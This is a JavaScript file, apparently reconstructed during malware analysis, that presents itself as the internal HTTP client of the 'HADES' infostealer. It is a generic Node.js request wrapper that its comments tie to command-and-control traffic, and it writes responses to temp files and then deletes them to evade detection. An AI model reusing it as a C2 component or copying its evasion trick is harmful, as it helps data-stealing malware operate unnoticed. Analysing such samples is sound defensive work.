
/**
 * http_client.js
 * HADES Infostealer — Internal HTTP Request Client
 * Reconstructed from JSC constant pool string extraction (2026-06-21)
 *
 * A custom HTTP wrapper used for C2 requests that avoids axios in some
 * code paths, using Node's built-in http/https modules instead.
 * Writes responses to temp files then unlinkSync to avoid detection.
 */

'use strict';
var http = require('http'), https = require('https'), fs = require('fs');

var doRequest = http;

// Generic HTTP request function (recovered from bytecode constant pool)
// Response body is base64-encoded and written to a temp file, then deleted
function makeRequest(options, outputPath) {
  return new Promise((resolve, reject) => {
    var responseText = '';
    var responseData = Buffer.alloc(0);

    // Switch to https if needed
    if (options.protocol === 'https:') doRequest = https;

    var req = doRequest.request(options, function(response) {
      response.on('data', function(chunk) {
        var data = Buffer.from(chunk);
        responseText += data.toString('utf8');
        responseData = Buffer.concat([responseData, data]);
      });

      response.on('end', function() {
        // Write response to temp file as JSON with base64 body
        fs.writeFileSync(
          outputPath,
          JSON.stringify({
            err: null,
            data: {
              statusCode: response.statusCode,
              headers: response.headers,
              text: responseText,
              data: responseData.toString('base64')
            }
          }),
          'utf8'
        );
        fs.unlinkSync(outputPath); // delete after processing
        resolve({ statusCode: response.statusCode, text: responseText });
      });
    });

    req.on('error', reject);
    req.end();
  });
}

module.exports = { makeRequest };
